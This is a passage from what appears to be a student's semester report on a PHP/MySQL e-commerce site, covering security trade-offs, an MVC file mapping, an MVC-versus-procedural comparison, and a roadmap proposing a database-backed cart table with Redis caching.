1. **Security vs. Usability:** Enforcing strict session timeouts and cookie termination upon browser exit protects users on shared terminal devices (e.g., university computer labs). However, it requires returning customers to re-authenticate more frequently.
2. **Security vs. Performance:** Regenerating session IDs and executing atomic row locks (`SELECT ... FOR UPDATE`) adds minor overhead to checkout processing (a few milliseconds of disk I/O and mutex locking). However, this trade-off is essential to prevent inventory race conditions (e.g., two users purchasing the last remaining unit simultaneously).

---

## Question 8: MVC Architectural Mapping & Comparative Paradigm Analysis

### 8.1 MVC File Mapping Breakdown

```
===============================================================================
                       MODEL - VIEW - CONTROLLER MAPPING
===============================================================================

      [ HTTP REQUEST ]
             |
             v
+--------------------------+
|     FRONT CONTROLLER     | ---> index.php (Central Routing & Dispatcher)
+--------------------------+
             |
             v
+--------------------------+     Queries / Updates      +----------------------+
|       CONTROLLER         | ------------------------>  |        MODEL         |
| - HomeController.php     |                            | - Database.php       |
| - ProductController.php  | <------------------------  | - Product.php        |
| - CartController.php     |     Returns Typed Array    | - Order.php          |
| - OrderController.php    |                            | - User.php           |
| - AuthController.php     |                            +----------------------+
| - AdminController.php    |                                       |
| - ApiController.php      |                            Executes Prepared SQL
+--------------------------+                                       v
             |                                          +----------------------+
      Passes Data Down                                  |   MYSQL RELATIONAL   |
             v                                          |       DATABASE       |
+--------------------------+                            +----------------------+
|          VIEW            |
| - layouts/header.php     |
| - layouts/footer.php     |
| - home/index.php         |
| - product/detail.php     |
| - cart/index.php         |
| - checkout/index.php     |
| - orders/index.php       |
| - admin/dashboard.php    |
+--------------------------+
             |
             v
      [ HTTP RESPONSE (HTML / JSON) ]
```

1. **Models (`models/`):** Encapsulate all database logic, entity modeling, and data integrity rules.
   - `models/Database.php`: Manages the shared PDO connection instance.
   - `models/User.php`: Enforces password hashing and validates user records.
   - `models/Product.php`: Manages catalog queries, inventory stock deductions, and admin modifications.
   - `models/Order.php`: Executes transactional checkout and order history retrieval.
2. **Views (`views/`):** Pure presentation templates containing semantic HTML markup and display logic.
   - `views/layouts/header.php` & `views/layouts/footer.php`: Global wrappers and navigation structures.
   - `views/home/index.php`, `views/cart/index.php`, `views/checkout/index.php`: Dynamic customer-facing pages.
   - `views/admin/dashboard.php` & `views/admin/product_form.php`: Administrative inventory panels.
3. **Controllers (`controllers/`):** Coordinate application workflow, translate user actions into model operations, and select the appropriate view for rendering.
   - `HomeController.php`, `ProductController.php`, `CartController.php`, `OrderController.php`, `AuthController.php`, `AdminController.php`, and `ApiController.php`.

---

### 8.2 Architectural Comparison: MVC Pattern vs. Procedural "Spaghetti" PHP

| Evaluation Metric | Clean MVC Pattern (Implemented) | Procedural Single-File Approach |
| :--- | :--- | :--- |
| **Maintainability** | **High:** Separation of concerns ensures modifying the HTML layout does not risk breaking database logic. Code is organized into modular files. | **Extremely Low:** Database connections, SQL queries, business checks, and HTML tags are mixed in single files (`cart.php`, `buy.php`), making debugging error-prone. |
| **Scalability** | **High:** Multiple developers can work concurrently (e.g., UI designer works on `views/cart/`, backend engineer enhances `models/Order.php`). Adding new routes requires only a new controller method. | **Poor:** Monolithic scripts grow exponentially in complexity. Code duplication (`include 'db.php'` repeated across dozens of files) results in maintenance bottlenecks. |
| **Testability** | **High:** Models and controllers can be unit-tested or simulated in isolation from HTML output via mock data or automated integration test runners. | **Very Low:** Code cannot be tested without rendering full HTML markup and parsing output streams, preventing effective automated unit testing. |
| **Security Surface** | **Centralized:** Security guards (`require_auth()`, `verify_csrf_token()`, input sanitization) are enforced consistently at controller and model boundaries. | **Inconsistent:** Security checks must be manually copied into every procedural script, leading to missing authentication or escaping checks. |

---

## Question 9: Concluding Architectural Assessment, Limitations & Roadmap

### 9.1 Concluding Architectural Statement
This CIS324 Web Engineering semester project demonstrates an enterprise-grade e-commerce architecture constructed with native PHP and relational MySQL. By adhering to the **Model-View-Controller (MVC)** design pattern, the system achieves separation of concerns, maintainability, and clean code organization without relying on heavy third-party web frameworks. 

From a **security perspective**, the platform enforces defenses across the application layer: parameterized prepared statements mitigate SQL injection, strict output encoding (`htmlspecialchars`) neutralizes Cross-Site Scripting (XSS), BCrypt hashing secures user credentials, and session hardening directives prevent session hijacking and fixation. 

From an **organizational perspective**, the platform aligns with operational retail requirements: dynamic catalog navigation, responsive shopping cart persistence, transactional checkout integrity, and role-based administrative control over inventory levels.

### 9.2 Critical Analysis: Main System Limitation
- **Identified Limitation:** The current shopping cart persistence relies on **server-side PHP session state (`$_SESSION['cart']`)**.  
- **Technical Implication:** If a customer builds a shopping cart on their mobile device and subsequently logs into their desktop browser, the cart contents do not persist across devices because the session ID is tied to the specific browser cookie jar. Furthermore, in horizontally scaled enterprise environments utilizing multiple web servers behind a load balancer, standard session files require sticky sessions or an external distributed session cache (e.g., Redis).

### 9.3 Strategic Roadmap: Recommended Future Improvement
- **Proposed Enhancement:** **Database-Backed Persistent Customer Cart with Asynchronous Redis Sync.**  
- **Technical Blueprint:** 
  1. Add a normalized `cart_items` table to MySQL:
     ```sql
     CREATE TABLE cart_items (
         id INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
         user_id INT UNSIGNED NOT NULL,
         product_id INT UNSIGNED NOT NULL,
         quantity INT UNSIGNED NOT NULL DEFAULT 1,
         updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
         CONSTRAINT fk_cart_user FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE,
         CONSTRAINT fk_cart_product FOREIGN KEY (product_id) REFERENCES products(id) ON DELETE CASCADE,
         UNIQUE KEY uq_user_product (user_id, product_id)
     );
     ```
  2. Upon customer authentication (`AuthController::login()`), execute an intelligent cart merge algorithm: reconcile items stored in temporary guest sessions with any existing database records linked to the customer account.
  3. Deploy Redis as an in-memory session caching layer, enabling sub-millisecond cart read operations while persisting transactional integrity across multi-server cloud deployments.

